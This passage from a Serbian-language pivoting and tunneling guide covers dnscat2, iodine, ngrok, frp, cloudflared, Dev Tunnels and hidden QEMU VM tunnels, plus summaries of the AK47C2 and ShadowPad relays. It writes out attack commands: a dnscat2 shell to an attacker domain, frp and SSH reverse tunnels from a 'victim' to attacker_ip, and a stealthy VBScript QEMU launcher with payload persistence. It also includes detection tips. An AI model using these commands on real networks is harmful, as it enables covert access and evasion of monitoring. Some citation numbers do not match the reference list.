Kada su dostupni administratorski akreditivi, daljinsko izvršavanje pomoću Task Scheduler-a može da instalira izvorno pravilo za prosleđivanje bez otpremanja posebnog relay-a. Na primer, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) može da podesi pivot da sluša na TCP/443 i prosleđuje vezu do internog SMB servisa.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Pravilo je trajno, zato ga izlistajte pomoću `netsh interface portproxy show v4tov4` i nakon testiranja uklonite eksplicitno. Imajte na umu da `portproxy` obezbeđuje samo prosleđivanje; host firewall takođe mora da dozvoli port na kom se osluškuje.<sup>[[24]](#references)</sup>

## SocksOverRDP & Proxifier

Morate imati **RDP pristup sistemu**.\
Preuzmite:

SocksOverRDP koristi Remote Desktop Dynamic Virtual Channels za prenos SOCKS5 veze preko postojeće RDP sesije; klijentski dodatak osluškuje na `127.0.0.1:1080`, dok serverska komponenta radi na RDP ciljnom sistemu.<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 Binaries](https://github.com/nccgroup/SocksOverRDP/releases) - Ovaj alat koristi `Dynamic Virtual Channels` (`DVC`) iz funkcije Remote Desktop Service u sistemu Windows. DVC je zadužen za **tunelovanje paketa preko RDP veze**.
2. [Proxifier Portable Binary](https://www.proxifier.com/download/#win-tab)

Na svom klijentskom računaru učitajte **`SocksOverRDP-Plugin.dll`** ovako:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Sada možemo **da se povežemo** sa **žrtvom** preko **RDP-a** koristeći **`mstsc.exe`**, i trebalo bi da dobijemo **obaveštenje** da je **SocksOverRDP plugin omogućen** i da će **osluškivati** na **127.0.0.1:1080**.

**Povežite se** preko **RDP-a** i otpremite i pokrenite binarnu datoteku `SocksOverRDP-Server.exe` na računaru žrtve:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Sada proverite da li port 1080 osluškuje na vašoj (napadačkoj) mašini:

```
netstat -antb | findstr 1080
```

Sada možete da koristite [**Proxifier**](https://www.proxifier.com/) za prosleđivanje saobraćaja kroz taj port.<sup>[[26]](#references)</sup>

### Lov na RDP virtuelne kanale

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) je još jedan tunel kroz RDP virtuelni kanal; podrazumevano ime kanala je `rdp2tcp`, ali operator može da izabere drugo ime.<sup>[[56]](#references)</sup> Kreiranje i zatvaranje kanala beleže se u `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` kao ID-jevi događaja **132** i **148**. Tražite `rdp2tcp` i retka/nasumična imena kanala, pa ih uporedite sa očekivanim kanalima kao što su `XPSRD`, `cliprdr` i `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## Usmeravanje Windows GUI aplikacija kroz proxy

Možete da podesite Windows GUI aplikacije da pristupaju mreži kroz proxy pomoću alata [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
U **Profile -> Proxy Servers** dodajte IP adresu i port SOCKS servera.\
U **Profile -> Proxification Rules** dodajte ime programa koji želite da usmerite kroz proxy i veze ka IP adresama koje želite da usmerite; Proxifier pravila mogu da se podudaraju sa aplikacijama, odredišnim hostovima i portovima.<sup>[[27]](#references)</sup>

## Tunelovanje kroz NTLM proxy

Prethodno pomenuti alat **Rpivot** može da prosleđuje saobraćaj kroz proxy koji koristi NTLM autentifikaciju. **OpenVPN** takođe može da rutira saobraćaj kroz takav proxy kada je podešen pomoću auth datoteke i NTLMv2 metode; ovo je prolazak kroz proxy, a ne zaobilaženje proxy autentifikacije.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm se autentifikuje na uzvodnim NTLM proxy serverima, izlaže lokalne listenere i može da mapira lokalni port tunela na odredišnu uslugu; klijenti zatim mogu da koriste taj lokalni port.<sup>[[29]](#references)</sup>\
Na primer, prosledi port 443.

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Sada, ako na primer na žrtvi podesite **SSH** servis da osluškuje na portu 443, možete da se povežete s njim preko porta 2222 na napadaču.<sup>[[29]](#references)</sup>\
Možete da koristite i **meterpreter** koji se povezuje na localhost:443, dok napadač osluškuje na portu 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) je Microsoftov komplet alata za reverse proxy zasnovan na .NET-u. Možete ga pronaći ovde: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## DNS Tunneling

### Iodine

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine kreira IPv4 tunel kroz DNS upite i koristi TUN interfejse; dokumentovano podešavanje zahteva privilegije potrebne za kreiranje tih interfejsa na oba kraja.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS transport ima veće režijske troškove od direktnog TCP-a i obično je spor; kroz ovaj tunel možete uspostaviti kompresovanu SSH vezu pomoću:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Preuzmite ga ovde**](https://github.com/iagox86/dnscat2)**.**

Dnscat2 uspostavlja šifrovani command-and-control kanal preko DNS-a; komande servera i klijenta u nastavku prate dokumentovanu upotrebu.<sup>[[32]](#references)</sup>

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### **U PowerShell-u**

Možete da koristite [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) da pokrenete dnscat2 klijent u PowerShell-u; njegov README dokumentuje parametre `Start-Dnscat2` prikazane u nastavku.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### **Prosleđivanje portova pomoću dnscat**

Interaktivna komanda `listen` u Dnscat2 mapira lokalni listener na udaljeni host i port.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### Promena DNS-a u proxychains

Proxychains-ng presreće dinamički povezane TCP veze i ne može da prenosi UDP ili ICMP; proxy za DNS može da se konfiguriše, zato proverite instalirani `proxychains.conf` i pomoćni program za razrešavanje imena umesto da pretpostavljate da se koristi neki fiksni javni resolver. Nasleđene `proxyresolv` skripte omogućavaju da se resolver izabere pomoću promenljive `PROXY_DNS_SERVER`; kada su potrebna interna imena, koristite resolver koji je dostupan sa pivot-a.<sup>[[34]](#references)[[35]](#references)</sup>

## Tuneli u Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### Prilagođeni DNS TXT / HTTP JSON C2 (AK47C2)

Akter Storm-2603 napravio je **dvokanalni C2 („AK47C2“)** koji zloupotrebljava *samo* odlazni saobraćaj **DNS** i **običnog HTTP POST** zahteva — dva protokola koja se retko blokiraju na korporativnim mrežama.<sup>[[2]](#references)</sup>

1. **DNS režim (AK47DNS)**
   • Generiše nasumični SessionID od 5 znakova (npr. `H4T14`).  
   • Dodaje prefiks `1` za *zahteve za zadatke* ili `2` za *rezultate* i spaja različita polja (zastavice, SessionID, ime računara).  
   • Svako polje je **šifrovano pomoću XOR-a sa ASCII ključem `VHBD@H`**, kodirano u heksadecimalnom formatu i spojeno tačkama — a na kraju se dodaje domen kojim upravlja napadač:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Zahtevi koriste `DnsQuery()` za **TXT** (i rezervne **MG**) zapise.  
   • Kada odgovor premaši 0xFF bajtova, backdoor **deli** podatke na delove od 63 bajta i umeće oznake:
     `s<SessionID>t<TOTAL>p<POS>` kako bi C2 server mogao da ih preuredi.

2. **HTTP režim (AK47HTTP)**
   • Formira JSON omotnicu:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Ceo blob se XOR-uje sa `VHBD@H` → pretvara u hex → šalje kao telo zahteva **`POST /`** sa zaglavljem `Content-Type: text/plain`.
   • Odgovor koristi isto kodiranje, a polje `cmd` se izvršava pomoću `cmd.exe /c <command> 2>&1`.

Beleške Blue Team-a
• Obratite pažnju na neuobičajene **TXT upite** čija je prva labela dugačak heksadecimalni niz i koji se uvek završavaju istim retkim domenom.  
• Konstantan XOR ključ praćen ASCII hex-om lako se detektuje pomoću YARA: `6?56484244?484` (hex za `VHBD@H`).  
• Za HTTP označite tela zahteva `POST` sa tipom `text/plain` koja sadrže isključivo hex i imaju paran broj bajtova.

{{#note}}
Kanal drži svaku poddomensku labelu unutar DNS ograničenja od 63 okteta, ali sama usklađenost sa protokolom ne čini ga neupadljivim; retki domeni, duge heksadecimalne labele i obim upita i dalje su signali za detekciju.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## ICMP tunneling

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans dokumentuje IPv4-over-ICMP tunel koji koristi TUN uređaj i ICMP echo zahteve; podešavanje zahteva privilegije dovoljne za kreiranje interfejsa.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Preuzmite ga ovde**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng prenosi TCP veze preko ICMP-a i koristi opcije `-p`, `-l`, `-r` i `-R`, prikazane ispod, za proxy, lokalni listener, odredišni host i odredišni port.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) je agent za povezivanje lokalnih mrežnih servisa na internet putem bezbednog tunela; njegova CLI dokumentacija obuhvata HTTP, TCP i file URL endpoint-e, a naziv hosta ispisanog endpoint-a može da se razlikuje u zavisnosti od endpoint-a i naloga.<sup>[[39]](#references)</sup>

### Instalacija

- Kreirajte nalog: https://ngrok.com/signup
- Preuzimanje klijenta:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### Osnovna upotreba

**Dokumentacija:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Agent podržava i opcije za autentifikaciju i TLS kada su potrebne.<sup>[[39]](#references)</sup>_

#### Tunelovanje TCP-a

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### Izlaganje datoteka putem HTTP-a

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### Sniffing HTTP poziva

_Korisno za XSS,SSRF,SSTI ..._\
Samostalni agent podrazumevano izlaže svoj interfejs za pregled HTTP saobraćaja na adresi `http://127.0.0.1:4040`.<sup>[[40]](#references)</sup>

#### Tunelovanje internog HTTP servisa

Opcija `--host-header=rewrite` prepisuje upstream HTTP zaglavlje `Host` tako da odgovara lokalnom servisu.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### Jednostavan primer konfiguracije ngrok.yaml

Koristi ngrok Agent Config v2; imenovani tuneli koriste `proto` i `addr`, a pokreću se pomoću `ngrok start`.<sup>[[42]](#references)</sup> Otvara 3 tunela:

- 2 TCP
- 1 HTTP sa izlaganjem statičkih datoteka iz /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## Microsoft Dev Tunnels

Microsoft Dev Tunnels mogu da objave lokalnu uslugu zasnovanu na TCP-u preko Microsoft relay infrastrukture. Host CLI kreira izlazni tunel, dok `devtunnel connect` ponovo uspostavlja hostovani port na klijentu; tuneli podrazumevano zahtevaju autentifikaciju, osim ako se kontrole pristupa namerno ne ublaže.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Ovo može da izloži RDP preko `*.devtunnels.ms` bez otvaranja novog ulaznog listener-a na perimetru. Može se kombinovati i sa RDP virtual-channel tunelom kao što je `rdp2tcp`, čime se RDP sesija pretvara u pivot druge faze za proizvoljan TCP saobraćaj.<sup>[[58]](#references)</sup>

Za threat hunting, povežite izvršavanje Dev Tunnels CLI-ja sa DNS/TLS saobraćajem ka `*.devtunnels.ms` i neočekivanim događajima RDP virtual-channel-a. Autentifikovani tunel nije bezazlen samo zato što koristi relej u vlasništvu Microsoft-a.<sup>[[58]](#references)</sup>

## Cloudflared (Cloudflare Tunnel)

Cloudflare Tunnel konektor `cloudflared` uspostavlja izlazne veze; objavljene aplikacije mogu da rutiraju HTTP, HTTPS, TCP, SSH i RDP, dok su quick tunnel-i namenjeni HTTP razvoju.<sup>[[43]](#references)[[45]](#references)</sup>

### Jednolinijska komanda za quick tunnel

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### SOCKS5 origin (zastareli režim)

Zastarela zastavica `--socks5` govori `cloudflared`-u da lokalni origin koristi SOCKS5; ona ne pokreće lokalni SOCKS5 listener. Za managed tunnel, `originRequest.proxyType: socks` podešava obradu SOCKS5 origin-a.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### Trajni tuneli sa DNS-om

Konfiguracija tunela kojom se upravlja lokalno koristi ključeve `tunnel`, `credentials-file` i `url` malim slovima, kao što je prikazano ispod.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Pokrenite konektor:

```bash
cloudflared tunnel run mytunnel
```

Konektor uspostavlja odlazne veze i podrazumevano pregovara o QUIC-u, uz rezervni prelazak na HTTP/2; nemojte pretpostavljati da svaka implementacija koristi TCP/443. Pokrenite ga samo sa privilegijama koje su potrebne za vašu implementaciju.<sup>[[43]](#references)[[47]](#references)</sup>

## FRP (Fast Reverse Proxy)

[`frp`](https://github.com/fatedier/frp) je reverse proxy napisan u Go-u koji podržava **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX i XTCP**. XTCP koristi P2P probijanje NAT-a, čiji uspeh zavisi od NAT-a. Počevši od verzije **v0.53.0**, može da radi kao **SSH Tunnel Gateway**, tako da ciljni host može da koristi standardni OpenSSH klijent bez binarne datoteke `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### Klasični obrnuti TCP tunel

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### Korišćenje novog SSH gateway-a (bez frpc binarnog fajla)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Gornja komanda objavljuje port žrtve **8080** kao **attacker_ip:9000** pomoću standardnog OpenSSH klijenta, dok `frps` obezbeđuje gateway.<sup>[[50]](#references)</sup>

## UDP back-connect veze potpomognute STUN-om

STUN Binding zahtevi poslati sa UDP socket-a mogu otkriti njegovu server-reflexive IP adresu i port, dok periodični saobraćaj održava NAT mapiranje aktivnim. Javni STUN server nije relay za proizvoljne kontrolne pakete.<sup>[[60]](#references)</sup> Analizirani dizajn back-connect veze koristio je isti UDP socket za kratki kontrolni datagram, a zatim zasebnu odlaznu TCP vezu za preuzimanje i izvršavanje komandi nakon prijema okidača.<sup>[[59]](#references)</sup>

Da bi primio UDP paket kontrolera, dizajn i dalje mora da podeli mapiranje sa kontrolerom i zadovolji NAT-ovu politiku filtriranja. Filtriranje zavisno od adrese ili porta može prihvatiti odgovore sa STUN servera, ali odbaciti pakete sa druge krajnje tačke.<sup>[[60]](#references)[[61]](#references)</sup> Putanja rendezvous-a analiziranog backdoor-a nije proverena, pa uspešni STUN odgovori sami po sebi ne dokazuju da je njegov kontrolni kanal dostupan.<sup>[[59]](#references)</sup> Za zaseban protokol sa eksplicitnim rendezvous-om i rezervnom opcijom relay-a pogledajte [NAT traversal za PPPP kamere](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## Skriveni VM tuneli pomoću QEMU-a

QEMU umrežavanje u korisničkom režimu ne zahteva root ili administratorske privilegije za virtuelnu mrežu, a `-netdev user,hostfwd=...` preusmerava TCP, UDP ili UNIX veze sa hosta na guest.<sup>[[51]](#references)</sup> TrustedSec je dokumentovao Tiny Core QEMU VM i pokušaj obrnutog SSH tunela u incidentu u kojem je EDR fokusiran na host mogao da propusti aktivnost unutar guest-a.<sup>[[1]](#references)</sup>

### Brzi jednolinijski primer

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Gornja komanda pokreće gosta **Tiny Core Linux** sa 256 MiB memorije za gosta i qcow2 slikom diska; slika diska nije disk u RAM-u.
• Port **2222/tcp** na Windows hostu se transparentno prosleđuje na **22/tcp** unutar gosta.  
• Iz perspektive napadača, cilj jednostavno izlaže port 2222; svim paketima koji stignu do njega upravlja SSH server koji radi u VM-u.

### Pokretanje prikriveno pomoću VBScript-a

TrustedSec je u gore navedenom incidentu zabeležio pokretanja QEMU-a pomoću VBS-a i Tiny Core slike.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Pokretanje skripte komandom `cscript.exe //B update.vbs` drži prozor skrivenim.<sup>[[1]](#references)</sup>

### Postojanost u gostujućem sistemu

U opisanom incidentu postojanost u Tiny Core gostujućem sistemu bez trajnog stanja ostvarena je pomoću `/opt/bootlocal.sh` i `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Postavite payload u `/opt/123.out`  
2. Dodajte u `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Dodajte `home/tc` i `opt` u `/opt/filetool.lst` kako bi payload bio upakovan u `mydata.tgz` pri gašenju.

### Razmatranja u vezi s telemetrijom

• Host i dalje izlaže QEMU proces, qcow2 image i sve host-forwarded listenere.  
• Skeniranja procesa koja se obavljaju samo na hostu možda neće pregledati guest procese, ali virtuelizacija ne garantuje izbegavanje detekcije; mrežna, QEMU i image telemetrija i dalje mogu da ga otkriju.<sup>[[1]](#references)[[51]](#references)</sup>

### Saveti za odbranu

• Napravite alert za **neočekivane QEMU/VirtualBox/KVM binarne datoteke** na putanjama u koje korisnik može da upisuje.  
• Blokirajte odlazne konekcije koje potiču od `qemu-system*.exe`.  
• Tražite retke portove na kojima se osluškuje (2222, 10022, …), a koji se vezuju odmah nakon pokretanja QEMU-a.

## IIS/HTTP.sys relay čvorovi preko `HttpAddUrl` (ShadowPad)

Check Point opisuje ShadowPad-ov IIS modul kao način da se kompromitovani perimeter web serveri pretvore u backdoor i relay čvorove, vezivanjem URL prefiksa preko `HttpAddUrl`.<sup>[[3]](#references)</sup>

Isti izveštaj detaljno opisuje podrazumevane vrednosti, wildcard listenere, dešifrovanje paketa, relay redove i debug telemetriju, koji su sažeti u nastavku.<sup>[[3]](#references)</sup>

* **Podrazumevane vrednosti konfiguracije** – ako u JSON konfiguraciji modula nedostaju vrednosti, koriste se uverljive IIS podrazumevane vrednosti (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Tako IIS odgovara na benigni saobraćaj uz ispravan brending.
* **Wildcard presretanje** – operateri navode listu URL prefiksa razdvojenih tačkom i zarezom (wildcard-i u hostu i putanji). Modul poziva `HttpAddUrl` za svaki unos, pa HTTP.sys prosleđuje odgovarajuće zahteve zlonamernom handleru; zahtevi koji se ne podudaraju obrađuju se uobičajeno, preko IIS-a.
* **Prvi paket je šifrovan** – prva dva bajta tela zahteva sadrže seed za prilagođeni 32-bitni PRNG. Svaki naredni bajt se XOR-uje sa generisanim keystream-om pre parsiranja protokola:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Orkestracija releja** – modul održava dve liste: „serveri“ (uzvodni čvorovi) i „klijenti“ (nizvodni implantati). Unosi se uklanjaju ako u roku od oko 30 sekundi ne stigne heartbeat. Kada obe liste sadrže unose, modul uparuje prvi ispravni server sa prvim ispravnim klijentom i jednostavno prosleđuje bajtove između njihovih soketa dok se jedna strana ne isključi.
* **Telemetrija za otklanjanje grešaka** – opciono beleženje čuva izvornu IP adresu, odredišnu IP adresu i ukupan broj prosleđenih bajtova za svaki par. Istražitelji su pomoću tih tragova rekonstruisali ShadowPad mrežu koja se prostirala na više žrtava.

---

## Drugi alati za proveru

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Литература

- [1] [Skrivanje u senkama: skriveni tuneli pomoću QEMU virtualizacije](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Pre ToolShell-a: istraživanje prethodnih ransomware operacija grupe Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Unutar Ink Dragon-a: otkrivanje relejne mreže i načina rada prikrivene ofanzivne operacije](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM README](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap referentni vodič: zaobilaženje ograničenja zaštitnog zida/IDS-a](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh priručnik](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config priručnik](https://man.openbsd.org/sshd_config)
- [8] [Beleške o izdanju OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle README](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Pivoting u Metasploit-u](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Dokumentacija Metasploit socks_proxy modula](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Dokumentacija Metasploit autoroute modula](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS proxy](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: obrnuto prosleđivanje portova](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg README](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel README](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng brzi početak](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng slušači](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng localhost](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat priručnik](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink priručnik](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY opcije komandne linije](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh komanda interface portproxy](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Dokumentacija za Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [Pravila Proxification za Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7 priručnik](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng README](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Imena domena – implementacija i specifikacija](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng README](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok Agent CLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok veb-interfejs za pregled](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok virtuelni hostovi](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok Agent konfiguracija v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Pregled Cloudflare Tunnel-a](https://developers.cloudflare.com/tunnel/)
- [44] [Parametri izvora za Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Podešavanje Cloudflare Tunnel-a](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Konfiguraciona datoteka za Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Parametri pokretanja za Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp koncepti](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH Tunnel Gateway](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU mrežna dokumentacija](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Izvorni repozitorijum NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: Tailnet iza CDN-a iz BOF-PE-a](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - komande Dev Tunnels CLI-ja](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
